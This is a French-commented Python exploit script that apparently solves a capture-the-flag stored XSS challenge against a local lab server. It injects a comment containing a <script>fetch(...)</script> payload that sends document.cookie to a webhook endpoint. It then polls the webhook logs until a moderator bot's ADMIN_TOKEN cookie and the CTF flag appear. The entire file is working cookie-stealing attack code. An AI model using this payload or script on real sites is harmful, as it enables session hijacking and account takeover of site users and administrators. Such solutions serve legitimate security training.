"""
Script d'exploitation automatisé pour le défi XSS Stockée (Cookie Stealing).
Injecte un payload JavaScript dans les commentaires et récupère le cookie du modérateur via l'endpoint webhook.
"""
import time
import requests

TARGET_URL = "http://localhost:8080"

def exploit(base_url: str = TARGET_URL):
    print(f"[*] Début de l'exploitation XSS Stockée sur {base_url}...")

    # 1. Nettoyage préalable des logs du webhook
    requests.post(f"{base_url}/api/webhook/clear")

    # 2. Injection du payload XSS
    # Le payload utilise fetch pour exfiltrer document.cookie vers /api/webhook
    payload = "<script>fetch('/api/webhook?cookie=' + encodeURIComponent(document.cookie))</script>"
    print(f"[*] Envoi du payload XSS : {payload}")

    r = requests.post(f"{base_url}/api/comments", json={
        "author": "SecuAudit",
        "content": payload
    })
    data = r.json()
    print(f"[+] Réponse serveur : {data.get('message')}")
    comment_id = data.get("id")

    # 3. Attente de la visite du bot modérateur
    print("[*] En attente de la consultation du bot modérateur...")
    flag = None
    for attempt in range(10):
        time.sleep(1)
        logs_res = requests.get(f"{base_url}/api/webhook/logs")
        logs = logs_res.json()
        for log in logs:
            query = log.get("query_params", "")
            if "ADMIN_TOKEN" in query:
                print(f"[+] Cookie exfiltré capturé : {query}")
                import re
                m = re.search(r"CTF\{[^}]+\}", query)
                if m:
                    flag = m.group(0)
                    break
        if flag:
            break

    if flag:
        print(f"\n[🏆] Flag extrait avec succès : {flag}")
        return flag
    else:
        print("[-] Échec de la récupération du flag.")
        return None

if __name__ == "__main__":
    import sys
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    exploit(url)
